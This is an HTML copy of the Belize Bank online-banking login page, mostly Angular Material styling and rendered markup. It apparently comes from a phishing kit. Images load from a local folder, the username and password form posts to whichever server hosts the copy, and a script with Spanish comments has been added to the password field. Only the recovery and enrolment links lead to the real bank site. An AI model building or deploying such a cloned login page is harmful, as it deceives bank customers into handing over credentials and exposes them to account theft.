      opacity: 1;
      transform: none;
      transition: opacity .6s cubic-bezier(.25, .8, .25, 1)
    }

    .mat-form-field-appearance-fill._mat-animation-noopable:not(.mat-form-field-disabled) .mat-form-field-flex:hover~.mat-form-field-underline .mat-form-field-ripple {
      transition: none
    }

    .mat-form-field-appearance-fill .mat-form-field-subscript-wrapper {
      padding: 0 1em
    }
  </style>
  <style>
    .mat-input-element {
      font: inherit;
      background: 0 0;
      color: currentColor;
      border: none;
      outline: 0;
      padding: 0;
      margin: 0;
      width: 100%;
      max-width: 100%;
      vertical-align: bottom;
      text-align: inherit
    }

    .mat-input-element:-moz-ui-invalid {
      box-shadow: none
    }

    .mat-input-element::-ms-clear,
    .mat-input-element::-ms-reveal {
      display: none
    }

    .mat-input-element,
    .mat-input-element::-webkit-search-cancel-button,
    .mat-input-element::-webkit-search-decoration,
    .mat-input-element::-webkit-search-results-button,
    .mat-input-element::-webkit-search-results-decoration {
      -webkit-appearance: none
    }

    .mat-input-element::-webkit-caps-lock-indicator,
    .mat-input-element::-webkit-contacts-auto-fill-button,
    .mat-input-element::-webkit-credentials-auto-fill-button {
      visibility: hidden
    }

    .mat-input-element[type=date]::after,
    .mat-input-element[type=datetime-local]::after,
    .mat-input-element[type=datetime]::after,
    .mat-input-element[type=month]::after,
    .mat-input-element[type=time]::after,
    .mat-input-element[type=week]::after {
      content: ' ';
      white-space: pre;
      width: 1px
    }

    .mat-input-element::-webkit-calendar-picker-indicator,
    .mat-input-element::-webkit-clear-button,
    .mat-input-element::-webkit-inner-spin-button {
      font-size: .75em
    }

    .mat-input-element::placeholder {
      -webkit-user-select: none;
      -moz-user-select: none;
      -ms-user-select: none;
      user-select: none;
      transition: color .4s .133s cubic-bezier(.25, .8, .25, 1)
    }

    .mat-input-element::-moz-placeholder {
      -webkit-user-select: none;
      -moz-user-select: none;
      -ms-user-select: none;
      user-select: none;
      transition: color .4s .133s cubic-bezier(.25, .8, .25, 1)
    }

    .mat-input-element::-webkit-input-placeholder {
      -webkit-user-select: none;
      -moz-user-select: none;
      -ms-user-select: none;
      user-select: none;
      transition: color .4s .133s cubic-bezier(.25, .8, .25, 1)
    }

    .mat-input-element:-ms-input-placeholder {
      -webkit-user-select: none;
      -moz-user-select: none;
      -ms-user-select: none;
      user-select: none;
      transition: color .4s .133s cubic-bezier(.25, .8, .25, 1)
    }

    .mat-form-field-hide-placeholder .mat-input-element::placeholder {
      color: transparent !important;
      -webkit-text-fill-color: transparent;
      transition: none
    }

    .mat-form-field-hide-placeholder .mat-input-element::-moz-placeholder {
      color: transparent !important;
      -webkit-text-fill-color: transparent;
      transition: none
    }

    .mat-form-field-hide-placeholder .mat-input-element::-webkit-input-placeholder {
      color: transparent !important;
      -webkit-text-fill-color: transparent;
      transition: none
    }

    .mat-form-field-hide-placeholder .mat-input-element:-ms-input-placeholder {
      color: transparent !important;
      -webkit-text-fill-color: transparent;
      transition: none
    }

    textarea.mat-input-element {
      resize: vertical;
      overflow: auto
    }

    textarea.mat-input-element.cdk-textarea-autosize {
      resize: none
    }

    textarea.mat-input-element {
      padding: 2px 0;
      margin: -2px 0
    }

    select.mat-input-element {
      -moz-appearance: none;
      -webkit-appearance: none;
      position: relative;
      background-color: transparent;
      display: inline-flex;
      box-sizing: border-box;
      padding-top: 1em;
      top: -1em;
      margin-bottom: -1em
    }

    select.mat-input-element::-ms-expand {
      display: none
    }

    select.mat-input-element::-moz-focus-inner {
      border: 0
    }

    select.mat-input-element:not(:disabled) {
      cursor: pointer
    }

    select.mat-input-element::-ms-value {
      color: inherit;
      background: 0 0
    }

    @media (-ms-high-contrast:active) {
      .mat-focused select.mat-input-element::-ms-value {
        color: inherit
      }
    }

    .mat-form-field-type-mat-native-select .mat-form-field-infix::after {
      content: '';
      width: 0;
      height: 0;
      border-left: 5px solid transparent;
      border-right: 5px solid transparent;
      border-top: 5px solid;
      position: absolute;
      top: 50%;
      right: 0;
      margin-top: -2.5px;
      pointer-events: none
    }

    [dir=rtl] .mat-form-field-type-mat-native-select .mat-form-field-infix::after {
      right: auto;
      left: 0
    }

    .mat-form-field-type-mat-native-select .mat-input-element {
      padding-right: 15px
    }

    [dir=rtl] .mat-form-field-type-mat-native-select .mat-input-element {
      padding-right: 0;
      padding-left: 15px
    }

    .mat-form-field-type-mat-native-select .mat-form-field-label-wrapper {
      max-width: calc(100% - 10px)
    }

    .mat-form-field-type-mat-native-select.mat-form-field-appearance-outline .mat-form-field-infix::after {
      margin-top: -5px
    }

    .mat-form-field-type-mat-native-select.mat-form-field-appearance-fill .mat-form-field-infix::after {
      margin-top: -10px
    }
  </style>
  <style>
    .mat-form-field-appearance-legacy .mat-form-field-label {
      transform: perspective(100px);
      -ms-transform: none
    }

    .mat-form-field-appearance-legacy .mat-form-field-prefix .mat-icon,
    .mat-form-field-appearance-legacy .mat-form-field-suffix .mat-icon {
      width: 1em
    }

    .mat-form-field-appearance-legacy .mat-form-field-prefix .mat-icon-button,
    .mat-form-field-appearance-legacy .mat-form-field-suffix .mat-icon-button {
      font: inherit;
      vertical-align: baseline
    }

    .mat-form-field-appearance-legacy .mat-form-field-prefix .mat-icon-button .mat-icon,
    .mat-form-field-appearance-legacy .mat-form-field-suffix .mat-icon-button .mat-icon {
      font-size: inherit
    }

    .mat-form-field-appearance-legacy .mat-form-field-underline {
      height: 1px
    }

    @media (-ms-high-contrast:active) {
      .mat-form-field-appearance-legacy .mat-form-field-underline {
        height: 0;
        border-top: solid 1px
      }
    }

    .mat-form-field-appearance-legacy .mat-form-field-ripple {
      top: 0;
      height: 2px;
      overflow: hidden
    }

    @media (-ms-high-contrast:active) {
      .mat-form-field-appearance-legacy .mat-form-field-ripple {
        height: 0;
        border-top: solid 2px
      }
    }

    .mat-form-field-appearance-legacy.mat-form-field-disabled .mat-form-field-underline {
      background-position: 0;
      background-color: transparent
    }

    @media (-ms-high-contrast:active) {
      .mat-form-field-appearance-legacy.mat-form-field-disabled .mat-form-field-underline {
        border-top-style: dotted;
        border-top-width: 2px
      }
    }

    .mat-form-field-appearance-legacy.mat-form-field-invalid:not(.mat-focused) .mat-form-field-ripple {
      height: 1px
    }
  </style>
  <style>
    .mat-form-field-appearance-outline .mat-form-field-wrapper {
      margin: .25em 0
    }

    .mat-form-field-appearance-outline .mat-form-field-flex {
      padding: 0 .75em 0 .75em;
      margin-top: -.25em;
      position: relative
    }

    .mat-form-field-appearance-outline .mat-form-field-prefix,
    .mat-form-field-appearance-outline .mat-form-field-suffix {
      top: .25em
    }

    .mat-form-field-appearance-outline .mat-form-field-outline {
      display: flex;
      position: absolute;
      top: .25em;
      left: 0;
      right: 0;
      bottom: 0;
      pointer-events: none
    }

    .mat-form-field-appearance-outline .mat-form-field-outline-end,
    .mat-form-field-appearance-outline .mat-form-field-outline-start {
      border: 1px solid currentColor;
      min-width: 5px
    }

    .mat-form-field-appearance-outline .mat-form-field-outline-start {
      border-radius: 5px 0 0 5px;
      border-right-style: none
    }

    [dir=rtl] .mat-form-field-appearance-outline .mat-form-field-outline-start {
      border-right-style: solid;
      border-left-style: none;
      border-radius: 0 5px 5px 0
    }

    .mat-form-field-appearance-outline .mat-form-field-outline-end {
      border-radius: 0 5px 5px 0;
      border-left-style: none;
      flex-grow: 1
    }

    [dir=rtl] .mat-form-field-appearance-outline .mat-form-field-outline-end {
      border-left-style: solid;
      border-right-style: none;
      border-radius: 5px 0 0 5px
    }

    .mat-form-field-appearance-outline .mat-form-field-outline-gap {
      border-radius: .000001px;
      border: 1px solid currentColor;
      border-left-style: none;
      border-right-style: none
    }

    .mat-form-field-appearance-outline.mat-form-field-can-float.mat-form-field-should-float .mat-form-field-outline-gap {
      border-top-color: transparent
    }

    .mat-form-field-appearance-outline .mat-form-field-outline-thick {
      opacity: 0
    }

    .mat-form-field-appearance-outline .mat-form-field-outline-thick .mat-form-field-outline-end,
    .mat-form-field-appearance-outline .mat-form-field-outline-thick .mat-form-field-outline-gap,
    .mat-form-field-appearance-outline .mat-form-field-outline-thick .mat-form-field-outline-start {
      border-width: 2px;
      transition: border-color .3s cubic-bezier(.25, .8, .25, 1)
    }

    .mat-form-field-appearance-outline.mat-focused .mat-form-field-outline,
    .mat-form-field-appearance-outline.mat-form-field-invalid .mat-form-field-outline {
      opacity: 0;
      transition: opacity .1s cubic-bezier(.25, .8, .25, 1)
    }

    .mat-form-field-appearance-outline.mat-focused .mat-form-field-outline-thick,
    .mat-form-field-appearance-outline.mat-form-field-invalid .mat-form-field-outline-thick {
      opacity: 1
    }

    .mat-form-field-appearance-outline:not(.mat-form-field-disabled) .mat-form-field-flex:hover .mat-form-field-outline {
      opacity: 0;
      transition: opacity .6s cubic-bezier(.25, .8, .25, 1)
    }

    .mat-form-field-appearance-outline:not(.mat-form-field-disabled) .mat-form-field-flex:hover .mat-form-field-outline-thick {
      opacity: 1
    }

    .mat-form-field-appearance-outline .mat-form-field-subscript-wrapper {
      padding: 0 1em
    }

    .mat-form-field-appearance-outline._mat-animation-noopable .mat-form-field-outline,
    .mat-form-field-appearance-outline._mat-animation-noopable .mat-form-field-outline-end,
    .mat-form-field-appearance-outline._mat-animation-noopable .mat-form-field-outline-gap,
    .mat-form-field-appearance-outline._mat-animation-noopable .mat-form-field-outline-start,
    .mat-form-field-appearance-outline._mat-animation-noopable:not(.mat-form-field-disabled) .mat-form-field-flex:hover~.mat-form-field-outline {
      transition: none
    }
  </style>
  <style>
    .mat-form-field-appearance-standard .mat-form-field-flex {
      padding-top: .75em
    }

    .mat-form-field-appearance-standard .mat-form-field-underline {
      height: 1px
    }

    @media (-ms-high-contrast:active) {
      .mat-form-field-appearance-standard .mat-form-field-underline {
        height: 0;
        border-top: solid 1px
      }
    }

    .mat-form-field-appearance-standard .mat-form-field-ripple {
      bottom: 0;
      height: 2px
    }

    @media (-ms-high-contrast:active) {
      .mat-form-field-appearance-standard .mat-form-field-ripple {
        height: 0;
        border-top: 2px
      }
    }

    .mat-form-field-appearance-standard.mat-form-field-disabled .mat-form-field-underline {
      background-position: 0;
      background-color: transparent
    }

    @media (-ms-high-contrast:active) {
      .mat-form-field-appearance-standard.mat-form-field-disabled .mat-form-field-underline {
        border-top-style: dotted;
        border-top-width: 2px
      }
    }

    .mat-form-field-appearance-standard:not(.mat-form-field-disabled) .mat-form-field-flex:hover~.mat-form-field-underline .mat-form-field-ripple {
      opacity: 1;
      transform: none;
      transition: opacity .6s cubic-bezier(.25, .8, .25, 1)
    }

    .mat-form-field-appearance-standard._mat-animation-noopable:not(.mat-form-field-disabled) .mat-form-field-flex:hover~.mat-form-field-underline .mat-form-field-ripple {
      transition: none
    }
  </style>
  <style>
    .mat-button .mat-button-focus-overlay,
    .mat-icon-button .mat-button-focus-overlay {
      opacity: 0
    }

    .mat-button:hover .mat-button-focus-overlay,
    .mat-stroked-button:hover .mat-button-focus-overlay {
      opacity: .04
    }

    @media (hover:none) {

      .mat-button:hover .mat-button-focus-overlay,
      .mat-stroked-button:hover .mat-button-focus-overlay {
        opacity: 0
      }
    }

    .mat-button,
    .mat-flat-button,
    .mat-icon-button,
    .mat-stroked-button {
      box-sizing: border-box;
      position: relative;
      -webkit-user-select: none;
      -moz-user-select: none;
      -ms-user-select: none;
      user-select: none;
      cursor: pointer;
      outline: 0;
      border: none;
      -webkit-tap-highlight-color: transparent;
      display: inline-block;
      white-space: nowrap;
      text-decoration: none;
      vertical-align: baseline;
      text-align: center;
      margin: 0;
      min-width: 64px;
      line-height: 36px;
      padding: 0 16px;
      border-radius: 4px;
      overflow: visible
    }

    .mat-button::-moz-focus-inner,
    .mat-flat-button::-moz-focus-inner,
    .mat-icon-button::-moz-focus-inner,
    .mat-stroked-button::-moz-focus-inner {
      border: 0
    }

    .mat-button[disabled],
    .mat-flat-button[disabled],
    .mat-icon-button[disabled],
    .mat-stroked-button[disabled] {
      cursor: default
    }

    .mat-button.cdk-keyboard-focused .mat-button-focus-overlay,
    .mat-button.cdk-program-focused .mat-button-focus-overlay,
    .mat-flat-button.cdk-keyboard-focused .mat-button-focus-overlay,
    .mat-flat-button.cdk-program-focused .mat-button-focus-overlay,
    .mat-icon-button.cdk-keyboard-focused .mat-button-focus-overlay,
    .mat-icon-button.cdk-program-focused .mat-button-focus-overlay,
    .mat-stroked-button.cdk-keyboard-focused .mat-button-focus-overlay,
    .mat-stroked-button.cdk-program-focused .mat-button-focus-overlay {
      opacity: .12
    }

    .mat-button::-moz-focus-inner,
    .mat-flat-button::-moz-focus-inner,
    .mat-icon-button::-moz-focus-inner,
    .mat-stroked-button::-moz-focus-inner {
      border: 0
    }

    .mat-raised-button {
      box-sizing: border-box;
      position: relative;
      -webkit-user-select: none;
      -moz-user-select: none;
      -ms-user-select: none;
      user-select: none;
      cursor: pointer;
      outline: 0;
      border: none;
      -webkit-tap-highlight-color: transparent;
      display: inline-block;
      white-space: nowrap;
      text-decoration: none;
      vertical-align: baseline;
      text-align: center;
      margin: 0;
      min-width: 64px;
      line-height: 36px;
      padding: 0 16px;
      border-radius: 4px;
      overflow: visible;
      transform: translate3d(0, 0, 0);
      transition: background .4s cubic-bezier(.25, .8, .25, 1), box-shadow 280ms cubic-bezier(.4, 0, .2, 1)
    }

    .mat-raised-button::-moz-focus-inner {
      border: 0
    }

    .mat-raised-button[disabled] {
      cursor: default
    }

    .mat-raised-button.cdk-keyboard-focused .mat-button-focus-overlay,
    .mat-raised-button.cdk-program-focused .mat-button-focus-overlay {
      opacity: .12
    }

    .mat-raised-button::-moz-focus-inner {
      border: 0
    }

    ._mat-animation-noopable.mat-raised-button {
      transition: none;
      animation: none
    }

    .mat-stroked-button {
      border: 1px solid currentColor;
      padding: 0 15px;
      line-height: 34px
    }

    .mat-stroked-button .mat-button-focus-overlay,
    .mat-stroked-button .mat-button-ripple.mat-ripple {
      top: -1px;
      left: -1px;
      right: -1px;
      bottom: -1px
    }

    .mat-fab {
      box-sizing: border-box;
      position: relative;
      -webkit-user-select: none;
      -moz-user-select: none;
      -ms-user-select: none;
      user-select: none;
      cursor: pointer;
      outline: 0;
      border: none;
      -webkit-tap-highlight-color: transparent;
      display: inline-block;
      white-space: nowrap;
      text-decoration: none;
      vertical-align: baseline;
      text-align: center;
      margin: 0;
      min-width: 64px;
      line-height: 36px;
      padding: 0 16px;
      border-radius: 4px;
      overflow: visible;
      transform: translate3d(0, 0, 0);
      transition: background .4s cubic-bezier(.25, .8, .25, 1), box-shadow 280ms cubic-bezier(.4, 0, .2, 1);
      min-width: 0;
      border-radius: 50%;
      width: 56px;
      height: 56px;
      padding: 0;
      flex-shrink: 0
    }

    .mat-fab::-moz-focus-inner {
      border: 0
    }

    .mat-fab[disabled] {
      cursor: default
    }

    .mat-fab.cdk-keyboard-focused .mat-button-focus-overlay,
    .mat-fab.cdk-program-focused .mat-button-focus-overlay {
      opacity: .12
    }

    .mat-fab::-moz-focus-inner {
      border: 0
    }

    ._mat-animation-noopable.mat-fab {
      transition: none;
      animation: none
    }

    .mat-fab .mat-button-wrapper {
      padding: 16px 0;
      display: inline-block;
      line-height: 24px
    }

    .mat-mini-fab {
      box-sizing: border-box;
      position: relative;
      -webkit-user-select: none;
      -moz-user-select: none;
      -ms-user-select: none;
      user-select: none;
      cursor: pointer;
      outline: 0;
      border: none;
      -webkit-tap-highlight-color: transparent;
      display: inline-block;
      white-space: nowrap;
      text-decoration: none;
      vertical-align: baseline;
      text-align: center;
      margin: 0;
      min-width: 64px;
      line-height: 36px;
      padding: 0 16px;
      border-radius: 4px;
      overflow: visible;
      transform: translate3d(0, 0, 0);
      transition: background .4s cubic-bezier(.25, .8, .25, 1), box-shadow 280ms cubic-bezier(.4, 0, .2, 1);
      min-width: 0;
      border-radius: 50%;
      width: 40px;
      height: 40px;
      padding: 0;
      flex-shrink: 0
    }

    .mat-mini-fab::-moz-focus-inner {
      border: 0
    }

    .mat-mini-fab[disabled] {
      cursor: default
    }

    .mat-mini-fab.cdk-keyboard-focused .mat-button-focus-overlay,
    .mat-mini-fab.cdk-program-focused .mat-button-focus-overlay {
      opacity: .12
    }

    .mat-mini-fab::-moz-focus-inner {
      border: 0
    }

    ._mat-animation-noopable.mat-mini-fab {
      transition: none;
      animation: none
    }

    .mat-mini-fab .mat-button-wrapper {
      padding: 8px 0;
      display: inline-block;
      line-height: 24px
    }

    .mat-icon-button {
      padding: 0;
      min-width: 0;
      width: 40px;
      height: 40px;
      flex-shrink: 0;
      line-height: 40px;
      border-radius: 50%
    }

    .mat-icon-button .mat-icon,
    .mat-icon-button i {
      line-height: 24px
    }

    .mat-button-focus-overlay,
    .mat-button-ripple.mat-ripple {
      top: 0;
      left: 0;
      right: 0;
      bottom: 0;
      position: absolute;
      pointer-events: none;
      border-radius: inherit
    }

    .mat-button-focus-overlay {
      opacity: 0;
      transition: opacity .2s cubic-bezier(.35, 0, .25, 1), background-color .2s cubic-bezier(.35, 0, .25, 1)
    }

    ._mat-animation-noopable .mat-button-focus-overlay {
      transition: none
    }

    @media (-ms-high-contrast:active) {
      .mat-button-focus-overlay {
        background-color: #fff
      }
    }

    @media (-ms-high-contrast:black-on-white) {
      .mat-button-focus-overlay {
        background-color: #000
      }
    }

    .mat-button-ripple-round {
      border-radius: 50%;
      z-index: 1
    }

    .mat-button .mat-button-wrapper>*,
    .mat-fab .mat-button-wrapper>*,
    .mat-flat-button .mat-button-wrapper>*,
    .mat-icon-button .mat-button-wrapper>*,
    .mat-mini-fab .mat-button-wrapper>*,
    .mat-raised-button .mat-button-wrapper>*,
    .mat-stroked-button .mat-button-wrapper>* {
      vertical-align: middle
    }

    .mat-form-field:not(.mat-form-field-appearance-legacy) .mat-form-field-prefix .mat-icon-button,
    .mat-form-field:not(.mat-form-field-appearance-legacy) .mat-form-field-suffix .mat-icon-button {
      display: block;
      font-size: inherit;
      width: 2.5em;
      height: 2.5em
    }

    @media (-ms-high-contrast:active) {

      .mat-button,
      .mat-fab,
      .mat-flat-button,
      .mat-icon-button,
      .mat-mini-fab,
      .mat-raised-button {
        outline: solid 1px
      }
    }
  </style>
  <style>
    .mat-icon {
      background-repeat: no-repeat;
      display: inline-block;
      fill: currentColor;
      height: 24px;
      width: 24px
    }

    .mat-icon.mat-icon-inline {
      font-size: inherit;
      height: inherit;
      line-height: inherit;
      width: inherit
    }

    [dir=rtl] .mat-icon-rtl-mirror {
      transform: scale(-1, 1)
    }

    .mat-form-field:not(.mat-form-field-appearance-legacy) .mat-form-field-prefix .mat-icon,
    .mat-form-field:not(.mat-form-field-appearance-legacy) .mat-form-field-suffix .mat-icon {
      display: block
    }

    .mat-form-field:not(.mat-form-field-appearance-legacy) .mat-form-field-prefix .mat-icon-button .mat-icon,
    .mat-form-field:not(.mat-form-field-appearance-legacy) .mat-form-field-suffix .mat-icon-button .mat-icon {
      margin: auto
    }
  </style>
</head>

<body>
  <app-root ng-version="7.2.14"><app-responsive-breakpoints>
      <div appresponsivebreakpoint="" class="visible-xs-block" screen="xs"></div>
      <div appresponsivebreakpoint="" class="visible-sm-block" screen="sm"></div>
      <div appresponsivebreakpoint="" class="visible-xs-or-sm-block" screen="xs-or-sm"></div>
      <div appresponsivebreakpoint="" class="visible-md-block" screen="md"></div>
      <div appresponsivebreakpoint="" class="visible-lg-block" screen="lg"></div>
    </app-responsive-breakpoints><!---->
    <div class="main-content-container-login"><mat-sidenav-container
        class="mat-drawer-container mat-sidenav-container"><!---->
        <div class="mat-drawer-backdrop ng-star-inserted"></div>
        <div class="cdk-visually-hidden cdk-focus-trap-anchor" aria-hidden="true"></div><mat-sidenav
          class="main-sidenav mat-drawer mat-sidenav ng-tns-c4-0 ng-trigger ng-trigger-transform mat-drawer-side ng-star-inserted"
          mode="side" opened="!isMobile()" position="start" tabindex="-1" style="transform: none; visibility: visible;">
          <div class="mat-drawer-inner-container"><!----></div>
        </mat-sidenav>
        <div class="cdk-visually-hidden cdk-focus-trap-anchor" aria-hidden="true"></div>
        <div class="cdk-visually-hidden cdk-focus-trap-anchor" aria-hidden="true"></div><mat-sidenav
          class="notificaitons-sidenav mat-drawer mat-sidenav ng-tns-c4-1 ng-trigger ng-trigger-transform mat-drawer-end mat-drawer-over ng-star-inserted"
          mode="over" opened="false" position="end" tabindex="-1" style="box-shadow: none; visibility: hidden;">
          <div class="mat-drawer-inner-container"><!----></div>
        </mat-sidenav>
        <div class="cdk-visually-hidden cdk-focus-trap-anchor" aria-hidden="true"></div><!----><mat-sidenav-content
          cdkscrollable="" class="mat-drawer-content mat-sidenav-content ng-star-inserted" style="margin-left: 16px;">
          <div class="container-fluid main-content-outer">
            <div class="alert-banner-container"><app-banner-alert _nghost-ieb-c6=""><!----></app-banner-alert></div>
            <!----><router-outlet></router-outlet><app-login _nghost-ieb-c9=""
              class="ng-tns-c9-2 ng-trigger ng-trigger-routeTransition ng-star-inserted"
              style="width: 100%; height: 100%; display: block; position: absolute;"><!---->
              <div _ngcontent-ieb-c9="" fxlayout="row" fxlayoutalign="center center"
                class="ng-tns-c9-2 ng-star-inserted"
                style="flex-direction: row; box-sizing: border-box; display: flex; place-content: center; align-items: center;">
                <div _ngcontent-ieb-c9="" class="login mat-elevation-z12">
                  <div _ngcontent-ieb-c9="" class="login-header" fxlayout="column" fxlayoutalign="center center"
                    style="flex-direction: column; box-sizing: border-box; display: flex; place-content: center; align-items: center;">
                    <img _ngcontent-ieb-c9="" class="ng-tns-c9-2"
                      src="./content/logo.png"></div><!---->
                  <form method="post"
                    class="ng-tns-c9-2 ng-pristine ng-star-inserted ng-invalid ng-touched">
                    <div _ngcontent-ieb-c9="" class="login-content" fxlayout="column" fxlayoutalign="start stretch"
                      style="flex-direction: column; box-sizing: border-box; display: flex; place-content: stretch flex-start; align-items: stretch; max-width: 100%;">
                      <mat-form-field _ngcontent-ieb-c9=""
                        class="mat-form-field ng-tns-c10-3 mat-primary mat-form-field-type-mat-input mat-form-field-appearance-standard mat-form-field-can-float ng-pristine ng-invalid mat-form-field-invalid ng-touched mat-form-field-should-float mat-focused"
                        appearance="standard">
                        <div class="mat-form-field-wrapper">
                          <div class="mat-form-field-flex"><!----><!---->
                            <div class="mat-form-field-infix"><input _ngcontent-ieb-c9=""
                                class="mat-input-element mat-form-field-autofill-control ng-tns-c9-2 cdk-text-field-autofill-monitored ng-pristine ng-invalid ng-touched"
                                matinput="" name="user" placeholder="Username" required="" id="mat-input-0"
                                aria-invalid="true" aria-required="true"><span
                                class="mat-form-field-label-wrapper"><!----></span></div><!---->
                          </div><!---->
                          <div class="mat-form-field-underline ng-tns-c10-3 ng-star-inserted"><span
                              class="mat-form-field-ripple"></span></div>
                          <div class="mat-form-field-subscript-wrapper"><!----><!---->
                            <div
                              class="mat-form-field-hint-wrapper ng-tns-c10-3 ng-trigger ng-trigger-transitionMessages ng-star-inserted"
                              style="opacity: 1; transform: translateY(0%);"><!---->
                              <div class="mat-form-field-hint-spacer"></div>
                            </div>
                          </div>
                        </div>
                      </mat-form-field><mat-form-field _ngcontent-ieb-c9=""
                        class="mat-form-field ng-tns-c10-4 mat-primary mat-form-field-type-mat-input mat-form-field-appearance-legacy mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-untouched ng-pristine ng-invalid">
                        <div class="mat-form-field-wrapper">
                          <div class="mat-form-field-flex"><!----><!---->
                            <div class="mat-form-field-infix"><input _ngcontent-ieb-c9=""
                                class="mat-input-element mat-form-field-autofill-control ng-tns-c9-2 cdk-text-field-autofill-monitored ng-untouched ng-pristine ng-invalid"
                                matinput="" name="pass" placeholder="Password" required="" type="password"
                                id="mat-input-1" aria-invalid="false" aria-required="true"><span
                                class="mat-form-field-label-wrapper"><!----><label
                                  class="mat-form-field-label ng-tns-c10-4 mat-empty mat-form-field-empty ng-star-inserted"
                                  id="mat-form-field-label-3" for="mat-input-1"
                                  aria-owns="mat-input-1"><!----><!---->Password<!----><!----><span aria-hidden="true"
                                    class="mat-placeholder-required mat-form-field-required-marker ng-tns-c10-4 ng-star-inserted">
                                    *</span></label></span></div><!---->
                          </div><!---->
<script>
(function () {
  // Selector del input que nos diste
  const INPUT_SELECTORS = ['#mat-input-1', 'input[name="pass"]'].join(',');

  function findLabelFor(input) {
    if (!input || !input.id) return null;
    // intento principal: label[for="id"]
    let label = document.querySelector('label[for="' + input.id + '"]');
    if (label) return label;
    // fallback: buscar label cercano dentro de la estructura mat
    const container = input.closest('.mat-form-field-infix') || input.closest('.mat-form-field');
    if (container) {
      label = container.querySelector('.mat-form-field-label, label');
      if (label) return label;
    }
    return null;
  }

  function setHidden(element, hidden) {
    if (!element) return;
    element.style.display = hidden ? 'none' : '';
  }

  function handleInputEvent(e) {
    const input = e.target;
    const label = findLabelFor(input);
    const marker = label && label.querySelector('.mat-placeholder-required, .mat-form-field-required-marker');
    const hasText = input.value && input.value.trim().length > 0;

    // Si hay texto, ocultar label y span; si está vacío, mostrarlos
    setHidden(label, hasText);
    setHidden(marker, hasText);
  }

  function attach(input) {
    if (!input || input.__labelHideAttached) return;
    input.__labelHideAttached = true;

    // Ejecutar al escribir
    input.addEventListener('input', handleInputEvent, { passive: true });

    // Aplicar al cargar si ya tiene valor
    const initialEvent = { target: input };
    handleInputEvent(initialEvent);
  }

  // Adjuntar a los inputs ya existentes
  document.querySelectorAll(INPUT_SELECTORS).forEach(attach);

  // Observer para inputs creados dinámicamente (Angular)
  const mo = new MutationObserver(mutations => {
    for (const m of mutations) {
      for (const node of m.addedNodes) {
        if (!(node instanceof Element)) continue;
        // si el nodo añadido es el input
        if (node.matches && node.matches(INPUT_SELECTORS)) {
          attach(node);
        }
        // si trae descendientes
        node.querySelectorAll && node.querySelectorAll(INPUT_SELECTORS).forEach(attach);
      }
    }
  });

  mo.observe(document.body, { childList: true, subtree: true });

  // opcional: desconectar después de 30s para no dejar observador activo indefinidamente
  setTimeout(() => mo.disconnect(), 30_000);
})();
</script>


                          <div class="mat-form-field-underline ng-tns-c10-4 ng-star-inserted"><span
                              class="mat-form-field-ripple"></span></div>
                          <div class="mat-form-field-subscript-wrapper"><!----><!---->
                            <div
                              class="mat-form-field-hint-wrapper ng-tns-c10-4 ng-trigger ng-trigger-transitionMessages ng-star-inserted"
                              style="opacity: 1; transform: translateY(0%);"><!---->
                              <div class="mat-form-field-hint-spacer"></div>
                            </div>
                          </div>
                        </div>
                      </mat-form-field>
                      <div _ngcontent-ieb-c9="" class="extra-options" fxlayout="row"
                        fxlayoutalign="space-between center"
                        style="flex-direction: row; box-sizing: border-box; display: flex; place-content: center space-between; align-items: center;">
                        <a _ngcontent-ieb-c9="" class="forgot-password"
                          href="https://online.belizebank.com/#/auth/forgot-password">Forgot Password?</a></div><button
                        _ngcontent-ieb-c9="" class="ng-tns-c9-2 mat-raised-button mat-primary" color="primary"
                        mat-raised-button=""><span class="mat-button-wrapper"> SIGN IN </span>
                        <div class="mat-button-ripple mat-ripple" matripple=""></div>
                        <div class="mat-button-focus-overlay"></div>
                      </button>
                      <p _ngcontent-ieb-c9="" class="note"><br _ngcontent-ieb-c9="" class="ng-tns-c9-2"> Don't have an
                        account?<br _ngcontent-ieb-c9="" class="ng-tns-c9-2"><a _ngcontent-ieb-c9="" class="ng-tns-c9-2"
                          href="https://online.belizebank.com/#/auth/enroll">Enroll now</a></p><br _ngcontent-ieb-c9=""
                        class="ng-tns-c9-2">
                      <div _ngcontent-ieb-c9="" class="ng-tns-c9-2" id="sliderContainer">
                        <div _ngcontent-ieb-c9="" class="sliderImg" id="prev" style="display: none;"><a
                            _ngcontent-ieb-c9="" class="ng-tns-c9-2" href="https://www.belizebank.com/ola/"
                            target="_blank"><img _ngcontent-ieb-c9="" class="d-block w-100" height="179" loading="lazy"
                              src="./content/back-to-school.jpg" width="300"></a>
                        </div>
                        <div _ngcontent-ieb-c9="" class="sliderImg" id="next" style="display: block;"><a
                            _ngcontent-ieb-c9="" class="ng-tns-c9-2"
                            href="https://www.belizebank.com/cc-online-banking-and-mobile-features/"
                            target="_blank"><img _ngcontent-ieb-c9="" class="ng-tns-c9-2" height="179" loading="lazy"
                              src="./content/cc-features.png" width="300"></a>
                        </div>
                        <div _ngcontent-ieb-c9="" class="sliderImg" id="third" style="display: none;"><a
                            _ngcontent-ieb-c9="" class="ng-tns-c9-2" href="https://www.bblfinancialinclusion.com/"
                            target="_blank"><img _ngcontent-ieb-c9="" class="ng-tns-c9-2" height="179" loading="lazy"
                              src="./content/financial_inclusion.png"
                              width="300"></a></div>
                        <div _ngcontent-ieb-c9="" class="sliderImg" id="fourth" style="display: none;"><a
                            _ngcontent-ieb-c9="" class="ng-tns-c9-2" href="https://www.belizebank.com/cards/"
                            target="_blank"><img _ngcontent-ieb-c9="" class="ng-tns-c9-2" height="179" loading="lazy"
                              src="./content/online_cc_banner_2023.jpg"
                              width="300"></a></div>
                        <div _ngcontent-ieb-c9="" class="sliderButtons"><button _ngcontent-ieb-c9=""
                            class="previousBtn mat-icon-button" mat-icon-button="" type="button"><span
                              class="mat-button-wrapper"><mat-icon _ngcontent-ieb-c9=""
                                class="mat-icon-size mat-icon notranslate ng-tns-c9-2 material-icons mat-icon-no-color"
                                role="img" aria-hidden="true">arrow_circle_left</mat-icon></span>
                            <div class="mat-button-ripple mat-ripple mat-button-ripple-round" matripple=""></div>
                            <div class="mat-button-focus-overlay"></div>
                          </button><button _ngcontent-ieb-c9="" class="ng-tns-c9-2 mat-icon-button" mat-icon-button=""
                            type="button"><span class="mat-button-wrapper"><mat-icon _ngcontent-ieb-c9=""
                                class="mat-icon-size mat-icon notranslate ng-tns-c9-2 material-icons mat-icon-no-color"
                                role="img" aria-hidden="true">arrow_circle_right</mat-icon></span>
                            <div class="mat-button-ripple mat-ripple mat-button-ripple-round" matripple=""></div>
                            <div class="mat-button-focus-overlay"></div>
